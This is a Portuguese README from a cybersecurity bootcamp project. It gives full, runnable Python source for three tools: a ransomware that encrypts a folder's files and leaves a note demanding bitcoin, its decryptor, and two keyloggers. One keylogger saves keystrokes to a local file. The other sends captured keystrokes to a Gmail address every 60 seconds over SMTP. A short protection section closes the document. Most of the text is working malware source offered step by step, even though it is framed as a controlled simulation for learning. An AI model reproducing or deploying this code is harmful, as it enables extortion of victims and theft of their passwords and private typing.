# ransomware e keylogger em python

Projeto feito durante o bootcamp Santander - cibersegurança do zero a prática.
O objetivo deste projeto foi simular como funcionam os malwares do tipo Ransomware e Keylogger em um ambiente controlado.

## Ransomware 
Para o teste do nosso ransomware primeiro criamos uma pasta chamada "test_files" que contém os arquivos "dados_confidenciais.txt" e "senhas.txt" que servirão de alvo para nosso malware.

Passo #1
importar dependências do nosso script:

```python
from cryptography.fernet import Fernet
import os
```
Passo #2
com as funções:
```python
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()
```
geramos e guardamos a chave que será usada para descriptografar os arquivos futuramente.

Passo #3
Criamos a função que irá criptografar o arquivo:
```python
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)
```
Passo #4
Criamos uma função para percorrer um diretório (pasta) e armazenar em uma lista os arquivos a serem criptografados.
```python
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
            for nome in arquivos:
                caminho = os.path.join(raiz, nome)
                if nome != "ransomware.py" and not nome.endswith(".key"):
                    lista.append(caminho)
    return lista 
```
Passo #5
Geramos uma função para enviar uma mensagem de resgate a vítima do nosso malware.
```python
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 10 bitcoins para o endereço X com o comprovante!\n")
        f.write("Após confirmarmos o pagamento enviaremos a chave para a recuperação dos dados")
```
Passo #6
Para finalizar definimos uma função main para garantir que tudo será executado na ordem correta.
```python
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")

if __name__=="__main__":
    main()
```

Agora que os arquivos foram criptografados vamos para a descriptografia
Passo #1
```python
def carregar_chave():
    return open("chave.key","rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo,"wb") as file:
        file.write(dados_descriptografados)
```
a primeira função carrega a chave no arquivo "chave.key" e a segunda função descriptografa o arquivo

Passo #2
```python

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
```
Aqui repetimos a função para encontrar os arquivos no diretório para eles serem descriptografados

Passo #3
```python
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```
Para finalizar garantimos que tudo será executado corretamente.

## Keylogger
Passo #1

Para dar inicio a nosso keylogger importamos a dependência:
```python
from pynput import keyboard
```
Passo #2
Com o objeto "ignorar" declaramos quais teclas não vão ser capturadas pelo nosso keylogger.
```python
ignorar = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}
```
Passo #3
```python
def on_press(key):
    try:
        with open("log.txt","a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC]")
            elif key in ignorar:
                pass
            else:
                f.write(f"[{key}]")
```
com esta função definimos que as teclas capturadas serão armazenadas em um arquivo chamado "log.txt", e também definimos como nosso keylogger irá se comportar com teclas específicas como:
```python
elif key == keyboard.Key.esc:
                f.write(" [ESC]")
```
que irá escrever "[ESC]" em nosso txt.
Passo #4
Por fim definimos um listener para nosso keylogger com o código:
```python
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

## Keylogger_email
Passo #1
Começamos importando as dependências:
```python
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
```
Passo #2
Definimos o email que vai enviar/receber os dados capturados pelo keylogger
```python
#Configurações de e-mail
EMAIL_ORIGEM = "exemplo@gmail.com"
EMAIL_DESTINO = "exemplo@gmail.com"
SENHA_EMAIL = "xxxx xxxx xxxx xxxx"
```
Passo #3
```python
def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)

        log = ""

    #Agendar envio a cada 60 segundos
    Timer(60, enviar_email).start()
```
Nesta função escrevemos o código que realizará o envio dos dados capturados para o email definido anteriormente também adicionamos um timer para enviar os dados a cada 60 segundos.

Passo #4
```python
def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log +="[<]"
        else:
            pass 
```
Nesta função configuramos o keylogger para saber quais teclas serão ignoradas e como ele irá reagir a teclas especificas.

Passo #5
```python

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
```
Nesta última função adicionamos um listener para capturar as teclas e iniciamos o a função que enviará os dados capturados pelo email.

## Como podemos nos proteger?
Para nos protegermos devemos ter serviços de antivírus e firewalls confiáveis e bem configurados, durante os testes do ransomwre por exemplo o microsoft defender do Windows excluiu o arquivo antes de eu conseguir executá-lo. também devemos ter conciência de como interagimos na internet ou seja não abrir links e executáveis suspeitos ou confiar em emails de remetentes desconhecidos.

